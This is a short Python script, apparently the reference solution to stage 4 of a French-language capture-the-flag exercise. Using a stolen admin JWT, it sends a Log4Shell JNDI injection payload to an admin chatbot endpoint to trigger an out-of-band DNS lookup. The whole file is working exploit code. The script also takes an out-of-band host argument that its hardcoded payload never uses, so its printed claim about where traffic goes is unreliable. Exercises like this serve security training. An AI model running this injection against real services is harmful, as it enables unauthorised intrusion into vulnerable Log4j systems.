#!/usr/bin/env python3
"""
Solution de référence — Épreuve 4.

Prérequis :
  - JWT admin obtenu à l'épreuve 3.
  - Un listener ou tcpdump sur dns-server.

Usage :
    python3 log4shell.py <web-url> <jwt> <oob-host>
"""
import sys, requests

def exploit(web, jwt, oob_host):
    payload = "${jndi:dns://probe/dns-server}"
    r = requests.post(
        f"{web}/admin/chatbot",
        json={"message": payload},
        headers={"Authorization": f"Bearer {jwt}"},
        timeout=5,
    )
    print("status:", r.status_code, "body:", r.text)
    print(f"[*] Le service envoie un datagramme UDP vers {oob_host}:53")

if __name__ == "__main__":
    if len(sys.argv) != 4:
        raise SystemExit("Usage: log4shell.py <web-url> <jwt> <oob-host>")
    web, jwt, oob = sys.argv[1], sys.argv[2], sys.argv[3]
    exploit(web, jwt, oob)
